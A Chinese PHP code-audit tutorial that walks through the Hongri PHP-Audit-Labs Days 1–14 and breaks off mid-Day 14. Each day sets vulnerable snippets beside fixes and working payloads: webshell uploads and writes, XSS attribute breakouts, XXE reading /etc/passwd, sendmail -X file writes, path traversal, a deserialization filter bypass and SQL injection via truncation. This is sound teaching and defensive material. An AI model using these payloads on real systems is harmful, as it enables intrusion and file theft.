# 红日 PHP-Audit-Labs · Day1–17 原理详解版

> 题目来源：PHP SECURITY CALENDAR 2017，红日安全 PHP-Audit-Labs 第一阶段。
> 

---

# 第 0 部分 · 读代码之前必须有的底子

## 0.1 代码审计在干什么：追一条数据

一句话：**追一条数据，看它从"用户能改的地方"走到"能造成后果的地方"，中间有没有人拦。**

三步，顺序不能乱：

```
① 找入口  哪些变量是用户能控制的
② 追去向  这个变量最后被塞进了哪个危险动作
③ 查过滤  从入口到去向之间，有没有拦、拦得干不干净
```

17 关全是这三步里某一步出错：

| 出错的环节     | 对应 Day                               |
| --------- | ------------------------------------ |
| ① 入口没认全   | Day12（键名也是输入）、Day16（\$_REQUEST\ 是拷贝） |
| ② 去向没认清   | Day3（类名被当文件名）、Day15（\PHP_SELF\ 被当常量） |
| ③ 过滤写错    | Day1（少个参数）、Day6（正则写漏）、Day9（只删一次）     |
| ④ 过滤了但没用上 | Day16（过滤 \$_GET\ 却用 \$_REQUEST\）     |
| ⑤ 拦了但没停下  | Day10（跳转没 exit）                      |

## 0.2 用户能控制的东西，比你以为的多

| 来源               | 说明              | 最常被忽略的                                               |
| ---------------- | --------------- | ---------------------------------------------------- |
| \$_GET\ \$_POST\ | 参数值             | **参数名**也可控（Day12）                                    |
| \$_COOKIE\       | cookie 值        | cookie 名                                             |
| \$_FILES\        | 上传文件            | \name\（原文件名）、\type\（MIME）都可伪造                        |
| \$_SERVER\       | 请求头映射           | \HTTP_*\ 全是头、\PHP_SELF\、\QUERY_STRING\、\REQUEST_URI\ |
| \php://input\    | 原始 body         | JSON 接口                                              |
| \$_REQUEST\      | GET+POST+Cookie | **是拷贝，不是引用**（Day16）                                  |
| 上传落地的文件名/目录名     | 由程序或用户决定        | 多后缀、特殊字符                                             |
| 序列化串 / JSON      | 反序列化入口          | **类名也在里面**（Day11）                                    |

记一条：凡是"从请求里长出来的字符串"，都当可控。

## 0.3 PHP 的四个默认行为，一半漏洞从这来

**① 松散比较 \==\ 先转类型**

```php
"1abc" == 1        // true
"0e123" == "0e456"  // true  （都当 0）
null == false       // true
"" == null          // true
"0" == false        // true
```

**② 字符串转数字：从左往右读，读到非数字停**

```
"7shell.php" -> 7        读到 s 停
" 12abc"     -> 12       前导空格忽略
"1.5abc"     -> 1.5      小数也认
"abc"        -> 0        一个数字都没有
"0x1A"       -> 0        不认十六进制
"1e3"        -> 1000     认科学计数法
```

**③ 危险的默认参数**

| 函数                       | 默认值                | 后果                    |
| ------------------------ | ------------------ | --------------------- |
| \in_array($n,$arr)\      | \$strict = false\  | 转类型后比较（Day1）          |
| \htmlspecialchars($s)\   | \ENT_COMPAT\       | 不转单引号（Day2）           |
| \class_exists($c)\       | \$autoload = true\ | 触发 \__autoload\（Day3） |
| \parse_str($s)\          | 无第二参数              | 污染当前作用域（Day7）         |
| \preg_replace($p,$r,$s)\ | \$limit = -1\（不限次） | 配合 \/e\ 执行代码（Day8）    |
| \str_replace($a,$b,$s)\  | 全量替换               | 顺序敏感，可被双写绕（Day9）      |

**④ 出错不一定停**

\header()\ 之后不 \exit\ 会继续跑（Day10）；\\ 抑制报错但逻辑照走；\assert\ 在老版本等于 \eval\。

## 0.4 危险函数清单（按后果分类）

审计不是逐文件读，是**先用关键词把危险点捞出来**，再看上下文。

| 后果        | 函数                                                                                                                                   |
| --------- | ------------------------------------------------------------------------------------------------------------------------------------ |
| **代码执行**  | \eval\ \assert\ \create_function\ \preg_replace(/e)\ \call_user_func\ \call_user_func_array\ \array_map\ \usort\ \include\ \require\ |
| **命令执行**  | \system\ \exec\ \shell_exec\ \passthru\ \popen\ \proc_open\ \pcntl_exec\ \mail\（第 5 参） \putenv\                                      |
| **文件读**   | \file_get_contents\ \readfile\ \fopen\ \file\ \show_source\ \highlight_file\ \parse_ini_file\                                        |
| **文件写/删** | \file_put_contents\ \fwrite\ \unlink\ \rename\ \rmdir\ \move_uploaded_file\ \copy\                                                   |
| **SQL**   | \query\ \exec\ \mysqli_query\ \mysql_query\ \prepare\（用错也危险）                                                                         |
| **反序列化**  | \unserialize\ \session_start\ \igbinary_unserialize\                                                                                 |
| **变量覆盖**  | \extract\ \parse_str\ \import_request_variables\ \compact\                                                                           |
| **信息泄露**  | \phpinfo\ \var_dump\ \print_r\                                                                                                       |

搜索顺序：先命令/代码执行（后果最重），再文件写/包含，最后 SQL。时间不够时先抓最狠的。

## 0.5 版本差异：有些洞在 PHP 7/8 已经死了

| 特性                    | 死在哪           | 影响                                   |
| --------------------- | ------------- | ------------------------------------ |
| \preg_replace\ 的 \/e\ | PHP 7.0 删除    | Day8 打不动                             |
| \assert\ 字符串当代码       | 7.2 弃用、8.0 移除 | Day10 打不动                            |
| \mysql_*\             | 7.0 删除        | 老 CMS 跑不起来                           |
| \ereg\ / \split\      | 7.0 删除        | 同上                                   |
| \create_function\     | 8.0 删除        | —                                    |
| \__autoload\          | 7.2 弃用、8.0 移除 | Day3 要老版本（或改成 spl_autoload_register） |
| \class_exists\ 路径穿越   | 5.3 之后收紧      | Day3 要 5.3 以前                        |
| 反序列化 \O:+1:\ 这类写法     | PHP 7 之后收紧    | Day11 的绕法要老版本                        |

所以 README 里"复现失败"的关，八成是版本问题，不是 payload 写错。先看 \php -v\ 和 \php.ini\。

---

# 第 1 部分 · Day1–Day17 逐关精讲

每关固定五段：**代码长什么样 → 函数怎么工作 → payload 怎么推出来 → 为什么开发者没发现 → 怎么修才对**。

## Day 1 · Wish List —— in_array 少写第三个参数

### 代码

```php
$name = $_FILES['file']['name'];        // 用户电脑上的文件名，完全可控
if (in_array($name, range(1, 24))) {      // 想限制成 1-24 的数字
    move_uploaded_file($_FILES['file']['tmp_name'], 'upload/' . $name);
}
```

### 函数怎么工作

```php
bool in_array ( mixed $needle , array $haystack [, bool $strict = FALSE ] )
```

第三个参数 \$strict\ 决定比较方式。\false\ 时，PHP **先把两边转成同一类型再比**，转成什么看**数组元素的类型**：

| 数组元素类型              | 比较方式              | 后果                   |
| ------------------- | ----------------- | -------------------- |
| 全是整数（\range(1,24)\） | 把 needle 转成**数字** | \7shell.php\ → 7     |
| 全是字符串               | 两边都当字符串比          | \0\ 和 \a\ 在 PHP8 下不等 |

### payload 怎么推出来

要过两个条件：① 文件名后缀是 \.php\ ② 转成数字落在 1..24。

```
7shell.php   数字 7    后缀 .php   通过
24shell.php  数字 24              通过
1x.php       数字 1               通过
```

上传后文件叫 \7shell.php\，Apache 看后缀是 php，照样执行。

### 为什么开发者没发现

他脑子里想的是"限制成数字 1-24"，代码写出来**看起来也是这个意思**。但 \false\ 默认值把"限制"变成了"转换后比较" —— **限制变成了放过**。

### 修：三种写法只有两种对

```php
// ① 加 true（对）
if (in_array($name, range(1,24), true)) { }

// ② 转数字再比（对，但语义变成"范围"）
$n = intval($name);
if ($n >= 1 && $n <= 24) { }

// ③ 用 == 比（错，同一个坑）
if ($name >= 1 && $name <= 24) { }    // 7shell.php >= 1 为真
```

### 真实案例（piwigo 2.7.1）

```php
if (!in_array($rate, $conf['rate_items'])) { die('bad rate'); }   // 数组是 array(0,1,2,3,4,5)
$query = "INSERT INTO piwigo_rate (...,rate,...) VALUES (...,$rate,...)";
```

\$rate\ 传 \1,1 and if(...)\：转数字是 1，过白名单；但拼进 SQL 时**原始字符串**进去了 → 注入成立。

**这就是"用转换后的值判断、用原始值使用"的经典错位。** 审计时看到"判断"和"使用"是两个变量/两种形态，就要警惕。

### 对应我的 lab

第 1 关：http://127.0.0.1/php2/Part1/lab/l1.php?id=3abc

---

## Day 2 · Twig —— htmlspecialchars 的默认参数

### 代码

```
Twig 模板：
<a href='{{ link|escape }}'>点我</a>
```

### 函数怎么工作

Twig 的 \escape\ 默认策略是 html，底层就是：

```php
htmlspecialchars($string, ENT_COMPAT | ENT_HTML401, 'UTF-8')
```

四个 flag 的差别（**背这张表**）：

| flag                 | &   | < > | "   | '      |
| -------------------- | --- | --- | --- | ------ |
| \ENT_COMPAT\（**默认**） | 转   | 转   | 转   | **不转** |
| \ENT_QUOTES\         | 转   | 转   | 转   | 转      |
| \ENT_NOQUOTES\       | 转   | 转   | 不转  | 不转     |

### payload 怎么推出来

属性用**单引号**包裹时，默认参数不转单引号：

```
link=' onmouseover='alert(1)
```

渲染成：

```html
<a href='' onmouseover='alert(1)'>点我</a>
```

属性被闭合，多出一个事件处理器。**不需要尖括号**，所以连 \<\ \>\ 的转义都拦不住。

### 为什么这一关重要

它推翻一个新手信念："我调了转义函数，所以安全"。

**转义函数的安全性 = 参数 × 输出位置。** 同一个 \htmlspecialchars\：

| 输出位置                  | 够不够                    |
| --------------------- | ---------------------- |
| HTML 正文               | 默认参数够                  |
| 单引号属性                 | 默认不够（要 ENT_QUOTES）     |
| 双引号属性                 | 够（但别忘 EVENT 也要防）       |
| \<script>\ 内          | **完全不够**，要 json_encode |
| \href\（\javascript:\） | 不够，要校验协议               |
| CSS / URL 参数          | 不够，要各自编码               |

### 修复

```php
htmlspecialchars($s, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8')
```

更好的做法：模板层统一双引号包裹属性；输出按位置用对应编码器（HTML 用 htmlspecialchars、JS 用 json_encode、URL 用 urlencode）。

### 延伸：不是 Twig 的锅

Twig 的 autoescape 默认开，但**手写 \|escape\ 会覆盖默认策略**，\|raw\ 直接关掉转义。框架给的安全默认值，最怕开发者手动改。审计时 grep \|raw\ 和 \|escape\。

---

## Day 3 · Snow Flake —— class_exists 触发 __autoload

### 代码

```php
// 入口
$controller = $_GET['c'];
if (class_exists($controller)) {          // 只想检查类是否存在
    $obj = new $controller();
}

// 自动加载
function __autoload($class) {
    require_once $class . '.php';          // 类名拼进路径
}
```

### 链条怎么连起来

```
class_exists(用户传的值)
  | 第二个参数 $autoload 默认 true
  v
PHP 找不到这个类 -> 调用 __autoload(名字)
  |
  v
__autoload 里 require_once 名字 . ".php"
  |
  v
名字 = ../../../../etc/passwd
require_once "../../../../etc/passwd.php"
```

**三个"看起来无害"的默认值叠在一起，变成了文件包含。**

### 为什么老版本能穿越

PHP 5.3 之前，\class_exists\ 对类名的合法性检查很松，允许 \/\ \.\ 这类字符。之后官方收紧（类名必须是合法标识符），**这条链在 5.4+ 基本打不动**。

### 就算不能穿越还能干什么

1. 让 \__autoload\ 去 require **任意已存在的 .php**（只要路径拼得出来）
2. 触发副作用（有些 \__autoload\ 里会写日志、连数据库、执行命令）

### 修复

```php
// ① 关掉自动加载
if (class_exists($c, false)) { }

// ② 类名白名单（最稳）
$allow = array('Home', 'User', 'Admin');
if (in_array($c, $allow, true)) { }

// ③ autoload 里做 basename
function my_autoload($class) {
    $class = basename(str_replace('\\', '/', $class));
    require_once __DIR__ . '/class/' . $class . '.php';
}
```

### 这类洞的通用名字：**"用户决定了名字"**

类名、函数名、变量名、文件名、模板名、方法名 —— 只要用户能决定**"程序要去找哪个东西"**，就可能是代码执行/文件包含。审计时找 \new $x\、\$x()\、\include $x\、\call_user_func($x)\。

### 对应我的 lab

第 7 关：\l7.php?p=../flag.txt\ —— 一样的"路径由用户拼"。

---

## Day 4 · False Beard —— XML 结构注入

### 代码

```php
$name = $_POST['name'];
$pass = $_POST['pass'];

$xml = "<account><name>$name</name><pass>$pass</pass></account>";
$acc = new SimpleXMLElement($xml);

if ($acc->name == 'admin' && $acc->pass == $pass) {   // 登录判断
}
```

### 原理：XML 和 SQL 是同一种病

```
SQL : "SELECT * FROM t WHERE id=$id"      -> $id 里塞 ' or 1=1 --
XML : "<account><name>$name</name>..."     -> $name 里塞 </name>...
```

两者都是**用字符串拼接构造结构化文档**，而用户输入里可以带**结构字符**（SQL 是引号，XML 是 \<\ \>\ \/\）。

### payload

```
name = x</name><pass>newpass</pass></account><account><name>admin
```

拼出来变成两个 account 节点，或者直接改写 pass 字段 —— 登录判断读到的是攻击者构造的那份。

### 更狠的玩法：XXE

如果解析时允许外部实体：

```xml
<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]>
<account><name>&x;</name></account>
```

\SimpleXMLElement\ 在老版本 + 未禁用实体会去读文件 → XXE。

PHP 8 起 \libxml\ 默认不加载外部实体（\libxml_disable_entity_loader\ 反而被废弃，因为默认安全了），现代环境打不动。但**老的 Java/PHP CMS 依然大量存在**。

### 修复

```php
// ① 别拼，用对象方法逐个赋值
$acc = new SimpleXMLElement('<account></account>');
$acc->addChild('name', htmlspecialchars($name));
$acc->addChild('pass', htmlspecialchars($pass));

// ② 或者根本不解析 XML，用数组/JSON
```

### 这一关的通用规律

**凡是"拼接生成结构化文本"的地方，都要当成注入点**：SQL、XML、JSON、LDAP、XPath、命令、模板、日志、Cookie、HTTP 头、CSV。

---

## Day 5 · postcard —— mail() 的第 5 个参数

### 代码

```php
mail($to, $subject, $message, $headers, $_POST['extra']);
```

### 函数签名

```php
bool mail ( string $to, string $subject, string $message
          [, string $additional_headers [, string $additional_parameters ]] )
```

第 5 个参数会被**原样拼到 sendmail 命令行**：

```
/usr/sbin/sendmail -t -i  <你传的额外参数>
```

### sendmail 的危险开关

| 参数                     | 作用              | 危害        |
| ---------------------- | --------------- | --------- |
| \-X 文件\                | 把整个 SMTP 会话写进文件 | **写任意文件** |
| \-O QueueDirectory=目录\ | 换队列目录           | 写到指定位置    |
| \-C 配置文件\              | 用指定配置           | 读任意文件     |
| \-f 地址\                | 发件人             | 正常用途      |

### payload

```
extra = -X /var/www/html/shell.php
```

再发一封正文含 PHP 代码的邮件；sendmail 的会话日志里会带上正文 → 文件里出现 \<?php ... ?>\ → 访问 \shell.php\ 执行。

注意 \-X\ 写进去的日志前面有杂内容，payload 通常要配合换行/注释处理，或写短马。

### 环境依赖

- 必须 Linux（Windows 下 \mail\ 走 SMTP，不调 sendmail）
- 必须装了 sendmail/postfix
- \php.ini\ 的 \sendmail_path\ 决定调什么

所以 Windows + phpstudy 下**永远复现不了**，看懂原理就行。

### 修复

不要传第 5 个参数；非要传就白名单：

```php
if (!preg_match('/^-f[a-zA-Z0-9.@_-]+$/', $extra)) { $extra = ''; }
```

---

## Day 6 · Forst Pattern —— 正则字符类写错 → 任意文件删除

### 代码

```php
$action = $_POST['action'];
$data   = $_POST['data'];

if ($action === 'delete') {
    $data = preg_replace('/[^a-z.-_]/i', '', $data);   // 想过滤掉非法字符
    unlink('cache/' . $data);
}
```

### 逐字符读这个正则（这一关的核心）

```
/[^a-z.-_]/i
```

| 片段         | 含义                                  |
| ---------- | ----------------------------------- |
| \[^ ... ]\ | **否定字符类**：匹配"不在这些字符里"的任意字符（匹配到的会被删） |
| \a-z\      | 小写字母（\/i\ 让大写也算）                    |
| \.-_\      | **这不是三个字符，是一个范围！**                  |

关键：**字符类里，\-\ 夹在两个字符中间就是"范围"**。\.\ 的 ASCII 是 46，\_\ 是 95，所以 \.-_\ = **46 到 95 的所有字符**：

```
46  .
47  /     <- 斜杠在这里！
48  0 ... 57 9
58  : ; < = > ? @
65  A ... 90 Z
91  [  92 \  93 ]  94 ^  95 _
```

**斜杠 47 落在允许范围里，根本不会被删。** 作者以为是"点、横线、下划线三个字符"，PHP 看到的是"从点到下划线的 50 个字符"。

### 验证（在 3v4l.org 跑）

```php
echo preg_replace('/[^a-z.-_]/i', '', '../../config.php');
// 输出：../../config.php   一个字符都没删
```

对比正确写法：

```php
echo preg_replace('/[^a-z._-]/i', '', '../../config.php');
// 输出：....config.php    斜杠被删了
```

（减号放在末尾或开头，才是字面量减号。）

### payload

```
action = delete
data   = ../../config.php
```

\unlink('cache/../../config.php')\ → 删掉上一级目录的 config.php。

### 真实案例（WeEngine 0.8）

README 里给的是 \web/source/site/category.ctrl.php\ → \file_delete($file)\，而 \$file\ 最终来自 \$_GPC['iconfile']\，**全程没有过滤**。这就是标准的三步：入口 \$_GPC\ → 去向 \file_delete\ → 过滤：无。

### 修复

```php
$data = basename($_POST['data']);                       // 直接干掉目录部分
$base = realpath('cache');
$file = realpath('cache/' . $data);
if ($file === false || strpos($file, $base) !== 0) { die('bad'); }
unlink($file);
```

**\realpath\ 之后做前缀校验**，是防目录穿越最可靠的办法（比"删点删斜杠"可靠得多，因为 \....//\、\..\/\、URL 编码、\..%2f\ 这些花样你永远删不干净）。

### 对应我的 lab

第 3 关：\l3.php?f=....//flag.txt\

---

## Day 7 · Bell —— parse_str 少写第二个参数 → 变量覆盖

### 代码

```php
$config = array('dbhost' => '127.0.0.1', 'dbuser' => 'root', 'dbpass' => 'root');

parse_str($_SERVER['QUERY_STRING']);     // 少写第二个参数！

$conn = new mysqli($config['dbhost'], $config['dbuser'], $config['dbpass']);
```

### 函数怎么工作

```php
void parse_str ( string $str [, array &$result ] )
```

**两个参数时**：把 \a=1&b=2\ 解析进 \$result\ 数组，安全。
**一个参数时**：把解析结果**注册成当前作用域的变量**，并且**覆盖同名变量**。

```php
$a = 'safe';
parse_str('a=hacked');
echo $a;      // hacked
```

### payload

```
?config[dbhost]=1.2.3.4&config[dbuser]=root&config[dbpass]=123456
```

\parse_str\ 把 \$config\ 整个换成攻击者的数组 → 程序连**攻击者自己的 MySQL**。

攻击者在那台 MySQL 里建一个同名库、同名表、写一条管理员记录 → 登录校验"通过"。

### 为什么这是"变量覆盖"的典型

变量覆盖的危害不在"改了一个变量"，而在于**程序的安全决策依赖的变量被换掉了**：数据库地址、是否管理员、模板路径、密钥。

### 修复

```php
parse_str($_SERVER['QUERY_STRING'], $out);   // 传第二个参数，结果进数组
```

### 变量覆盖全家福（这张表要背）

| 函数/语法                                         | 危险条件                           | 现代状态       |
| --------------------------------------------- | ------------------------------ | ---------- |
| \extract($arr)\                               | 第二参默认 \EXTR_OVERWRITE\（覆盖已有变量） | 仍存在        |
| \parse_str($s)\                               | 不传第二参                          | 仍存在        |
| \$$k\（可变变量）                                   | \$k\ 可控                        | 仍存在        |
| \import_request_variables()\                  | 把 GET/POST/Cookie 注册成变量        | PHP 5.4 移除 |
| \register_globals = On\                       | 所有请求参数自动变全局变量                  | PHP 5.4 移除 |
| \foreach($_GET as $k=>$v) { $$k = $v; }\      | 手写的覆盖                          | 仍存在        |
| \session_start()\ + \session.upload_progress\ | session 反序列化                   | 配置相关       |

\extract\ 的第二个参数有几种模式，只有一种安全：

```php
extract($arr, EXTR_SKIP);      // 已存在的变量不覆盖（相对安全）
extract($arr, EXTR_OVERWRITE); // 默认，覆盖一切
extract($arr, EXTR_PREFIX_ALL, 'p');  // 全部加前缀，最安全
```

### 对应我的 lab

第 4 关（\?admin=1\ 直接覆盖 \$admin\）、第 5 关（\$$k\，POST \isAdmin=yes\）。

---

## Day 8 · Candle —— preg_replace 的 /e 修饰符

### 代码

```php
$regex = '/' . $_GET['pattern'] . '/e';       // pattern 用户可控
preg_replace($regex, 'strtolower("\\1")', $_GET['value']);
```

### /e 到底做了什么

正常 \preg_replace\：匹配到的部分**替换成 replacement 字符串**。
带 \/e\：替换完成后，把结果**当成 PHP 代码 eval 一次**。

```php
preg_replace('/(.*)/e', 'phpinfo()', 'x');   // 执行 phpinfo()
```

### 为什么 pattern 可控很致命

pattern 可控意味着**你可以控制捕获组抓到什么**，而捕获组（\\1\）会进入 eval 的字符串里。经典利用是构造 pattern 让 \\1\ 捕获到 \system('id')\ 这类内容。

### 现状

**PHP 7.0 起 \/e\ 被彻底删除**，现在只会看到警告 \preg_replace(): The /e modifier is no longer supported\。这关今天是"历史题 + 面试题"。

### 修复

```php
preg_replace_callback($regex, function($m) { return strtolower($m[1]); }, $s);
```

### 这个知识点在今天的等价物

\/e\ 死了，但"**把字符串当代码跑**"的函数没死：\eval\、\assert\(<=7.1)、\create_function\(<=7.4)、\call_user_func\ + 可控函数名、\usort\ + 可控回调名、模板引擎的表达式求值。审计时搜这些。

---

## Day 9 · Rabbit —— str_replace 只"删一次"

### 代码

```php
$file = str_replace('../', '', $_GET['file']);
include $file;
```

### 为什么 \....//\ 能过

\str_replace\ 是**一遍扫描**：它从左到右找 \../\，找到就删，删完**不会回头重新检查拼起来的新字符串**。

```
输入:  . . . . / /        （4 个点 + 2 个斜杠）
              ^^^ 这里正好是 "../"（第 3、4 个字符 + 第 1 个斜杠）

删掉后: . . /              （剩前 2 个点 + 后 1 个斜杠）
        ^^^ 变成 "../" 了
```

同理：\..././\、\....\/\、\..%2f\（如果没先 urldecode）、\..%252f\（双重编码，程序解码两次时生效）。

### payload

```
?file=....//....//....//etc/passwd
```

### 修复

```php
// ① 循环删到不再变化（治标）
do { $old = $file; $file = str_replace('../', '', $file); } while ($old !== $file);

// ② basename（治本，但会改变语义）
$file = basename($_GET['file']);

// ③ realpath + 前缀校验（最稳）
$base = realpath(__DIR__ . '/pages');
$real = realpath($base . '/' . $_GET['file']);
if ($real === false || strpos($real, $base) !== 0) { die('bad'); }
```

### 这一关的通用规律

**"删掉危险字符"永远不如"只允许安全字符"**（黑名单 vs 白名单）。而且任何单次替换都可能被"嵌套构造"绕过：\<scr<script>ipt>\、\selselectect\、\....//\ 全是同一个思想。

### 对应我的 lab

第 3 关：\l3.php?f=....//flag.txt\

---

## Day 10 · Anticipation —— 检测到攻击了，但没停

### 代码

```php
extract($_POST);                          // 1. 用户输入直接注册成变量

if (!isset($pi) || !is_numeric($pi)) {    // 2. 不是数字就"赶走"
    goAway();                             //    记录日志 + header 跳转
}

assert('$pi == 3.14');                    // 3. 断言
```

```php
function goAway() {
    error_log('Illegal access');
    header('Location: /error/');           // 没有 exit！
}
```

### 三个问题叠在一起

**问题一：\extract($_POST)\ 让 \pi\ 可控**

\extract\ 默认 \EXTR_OVERWRITE\，POST 一个 \pi=xxx\ 就能定义或覆盖 \$pi\。

**问题二：\goAway()\ 只跳转不退出**

\header('Location: ...')\ 只是往响应头里加一行，PHP 脚本照样往下跑。要真正停下必须 \exit\ 或 \die\。

```
浏览器看到的：302 Location: /error/
服务器实际做的：继续执行 assert(...)
```

**问题三：\assert\ 在旧版本等于 \eval\**

PHP 5 / 7.0 里，\assert('字符串')\ 会把这个字符串当 PHP 代码执行。

### payload

```
POST: pi=phpinfo()
```

流程：\extract\ 得到 \$pi = "phpinfo()"\ → \is_numeric\ 为假 → \goAway()\ 加了个 302 头 → 没退出 → \assert('phpinfo() == 3.14')\ → 执行 \phpinfo()\。

浏览器看不到（因为响应头说要跳转），用 Burp 看响应体就能看到 phpinfo 输出。

### 为什么这是审计里最值钱的一类

因为它看起来有防御。你扫代码看到 \if (!is_numeric(...)) { goAway(); }\ 会以为这里防住了，真正要问的是三件事：

1. \goAway()\ 里有没有 \exit\？
2. \exit\ 是不是在所有分支上？
3. 就算退出了，退出之前有没有已经执行副作用（写文件、发请求）？

### 修复

```php
function goAway() {
    error_log('Illegal access');
    header('Location: /error/');
    exit;                                  // 关键
}
```

另外：\assert\ 里永远不放变量；PHP 7.2+ 的 \assert\ 不再 eval 字符串，但这行代码本身就该删。

### 环境

PHP 7.2 起 \assert\ 字符串模式弃用、8.0 移除，现代环境打不动。但"跳转没 exit"这个逻辑错误在任何版本、任何语言里都成立（Java 的 \sendRedirect\ 后不 return、Node 的 \res.redirect\ 后不 return 同理）。

### 对应我的 lab

第 4 关：\?admin=1\ 直接覆盖 \$admin\。

---

## Day 11 · Pumpkin Pie —— 反序列化前的正则被绕过

### 代码

```php
class Template {
    public function __construct($data) {
        $this->loadData($data);
    }

    private function loadData($data) {
        if (substr($data, 0, 2) == 'O:') { return; }      // 不许以 O: 开头
        if (preg_match('/O:[0-9]:/', $data)) { return; }   // 不许出现 O:数字:
        return unserialize($data);
    }
}

new Template($_COOKIE['data']);      // 入口：cookie
```

### 两道门的真正漏洞

**第一道 \substr($data,0,2) == 'O:'\**：只检查开头两个字符。

用数组包一层就绕过：

```
a:1:{i:0;O:4:"Evil":0:{}}
^ 开头是 a:，不是 O:
```

**第二道 \/O:[0-9]:/\**：要求 \O:\ 后面紧跟一个数字。

而 PHP 的反序列化解析器（\var_unserializer.c\）在读到 \O:\ 之后允许一个加号，再读数字。所以：

```
a:1:{i:0;O:+4:"Evil":0:{}}
             ^ 加号，正则匹配不到
```

两个绕法合起来就是完整的 bypass：\data = a:1:{i:0;O:+4:"Evil":0:{}}\，URL 编码后塞进 Cookie。

### 为什么"过滤字符串"防不住反序列化

因为反序列化的合法语法空间非常大：

| 你以为的写法       | 等效写法                              |
| ------------ | --------------------------------- |
| \O:4:"Evil"\ | \O:+4:"Evil"\、\O:004:"Evil"\（老版本） |
| 直接给对象        | 数组套对象、嵌套数组、引用 \R:1;\              |
| \O:\         | \C:\（实现了 Serializable 的类）         |

你写正则永远追不上解析器。

### 正确做法

```php
// PHP 7+：白名单类
$obj = unserialize($data, ['allowed_classes' => ['SafeClass']]);

// 或者干脆不用序列化，用 JSON
$obj = json_decode($data, true);
```

### 这一关的心法

安全边界不在"字符串长得像不像对象"，而在"允许反序列化哪些类"。只要没有可用的 POP 链（魔术方法链），就算反序列化成功也打不动。所以防御有两层：① 限制类 ② 别让危险类在 \__destruct\ / \__wakeup\ 里做危险动作。

### 对应我的 lab

第 9 关：\d=O:4:"Flag":1:{s:3:"cmd";s:4:"show";}\（\__wakeup\ 执行）。

---

## Day 12 · String Lights —— 只处理了值，忘了键

### 代码

```php
$query = '';
foreach ($_GET as $key => $value) {
    $value = (int)$value;                      // 只把值转成整数
    $query .= $key . '=' . $value . '&';       // 键原样拼进去
}
echo "<a href='index.php?" . htmlentities($query) . "'>刷新</a>";
```

### 问题在哪

\$_GET\ 的**键**和**值**都是用户输入：

```
?a=1        -> 键是 a，值是 1
?a'=1       -> 键是 a'，值是 1
```

代码只对 \$value\ 做了 \(int)\，**\$key\ 一个字符都没处理**，直接拼进 \$query\。

### 为什么 htmlentities 没救回来

两个原因：

1. \htmlentities\ 默认参数是 \ENT_COMPAT\ —— **不转单引号**（和 Day2 一模一样）
2. 输出位置是**单引号包裹的属性** \<a href='index.php?...'>\

### payload

```
?a' onclick='alert(1)=1
```

拼出来的 HTML：

```html
<a href='index.php?a' onclick='alert(1)=1&'>刷新</a>
```

点击链接执行 JS。

### 这一关真正教的东西

**参数名是输入，不是"程序的一部分"。** 新手有个错误直觉：值才是用户填的，名字是开发者起的。实际上整个 query string 都是用户构造的。

同理要注意：Cookie 名、上传文件名、HTTP 头名（有些框架会把它当数组键遍历）、JSON 的键。

### 修复

```php
foreach ($_GET as $key => $value) {
    if (!preg_match('/^[a-zA-Z0-9_]+$/', $key)) { continue; }   // 键也白名单
    $query .= urlencode($key) . '=' . (int)$value . '&';
}
echo htmlspecialchars($query, ENT_QUOTES, 'UTF-8');
```

---

## Day 13 · Turkey Baster —— addslashes 被 substr 截断

### 代码

```php
function sanitizeInput($s) {
    $s = addslashes($s);              // 转义 ' " \ 和 NUL
    if (strlen($s) > 20) {
        $s = substr($s, 0, 20);       // 超长截断
    }
    return $s;
}

$user = sanitizeInput($_POST['user']);
$pass = sanitizeInput($_POST['passwd']);

$sql = "select count(p) from user where user = '$user' AND password = '$pass'";
```

### addslashes 到底加了什么

| 原字符 | 变成   |
| --- | ---- |
| \'\ | \\'\ |
| \"\ | \\"\ |
| \\\ | \\\\ |
| NUL | \\0\ |

看起来没问题 —— 单引号被转义，闭合不了。

### 但是截断了

关键顺序：**先 addslashes（变长），再 substr（截 20 个字符）**。

输入 19 个普通字符 + 1 个单引号，共 20 个字符：

```
输入：1234567890123456789'
addslashes 后：1234567890123456789\'     （21 个字符，末尾多了个反斜杠）
substr(0,20) 后：1234567890123456789\      （反斜杠被留下，单引号被砍掉）
```

于是拼进 SQL 的是：

```sql
select count(p) from user where user = '1234567890123456789\' AND password = '$pass'
```

那个反斜杠把**后面的单引号转义了**（\\'\ 在 SQL 里是一个字面的单引号），于是字符串没有闭合，\AND password\ 变成了 user 字符串的一部分 —— **单引号逃逸**。

### payload

```
user   = 1234567890123456789'      （19 个数字 + 1 个单引号，共 20 字符）
passwd = or 1=1#
```

拼出来：

```sql
select count(p) from user where user = '1234567890123456789\' AND password = 'or 1=1#'
```

\#\ 注释掉尾部的引号和括号，\or 1=1\ 让 where 恒真 → 返回所有行 → count > 0 → 登录成功。

### 真实的教训

**"转义"和"截断"同时出现时，顺序决定安全。**

- 先截断后转义：安全（转义在最终字符串上做）
- 先转义后截断：**可能把转义符留下、把被转义的字符砍掉** → 反斜杠变成"单独的转义符"

这跟 Java 里的 \String.substring\ 截断 emoji、UTF-8 宽字节是一个家族的问题。

### 修复

```php
$user = substr($s, 0, 20);        // 先截断
$user = addslashes($user);        // 再转义
// 但真正的修复是：用预处理语句，别拼字符串
```

---

## Day 14 · Snowman —— 构造函数里 extract，析构函数里写文件

### 代码

```php
class Carrot {
    private $id;
    private $shell;

    public function __construct() {
        extract($_GET);               // 用户输入注册成变量
    }

    public function __destruct() {
        file_put_contents($this->id . '.txt', $this->shell);
    }
}
```

### 两段危险各占一半

**构造函数：\extract($_GET)\**

在**方法内部**调用 \extract\，它注册的是**方法作用域的局部变量**，不是属性。那它怎么能改到 \$this->id\？

关键在这个类的属性是 \private $id\，而 \extract\ 生成的变量叫 \$id\ —— 在方法体里，\$id\ 是一个普通局部变量。**真正让攻击生效的，是后面把 \$id\ 当成了属性用**（或类里有 \$this->id = $id\ 这类赋值）。不同版本代码细节不同，但思路一致：

```
$_GET['id']    -> $id    -> 后面作为文件名的一部分
$_GET['shell'] -> $shell -> 后面作为写入内容
```

**析构函数：\file_put_contents(路径, 内容)\**

路径和内容**双可控**，这就是"任意文件写入"，直接写 webshell。

### payload（README 给的）

```
?id=../var/www/html/shell.php&shell=',)%0a<?php phpinfo();?>//
```

为什么 \shell\ 里要写 \',)%0a\ 和 \//\？

因为程序写文件时，内容很可能是被包在某个结构里的（比如写进一个 PHP 数组或配置），例如：

```php
file_put_contents($file, "<?php return array('a' => '" . $shell . "');");
```

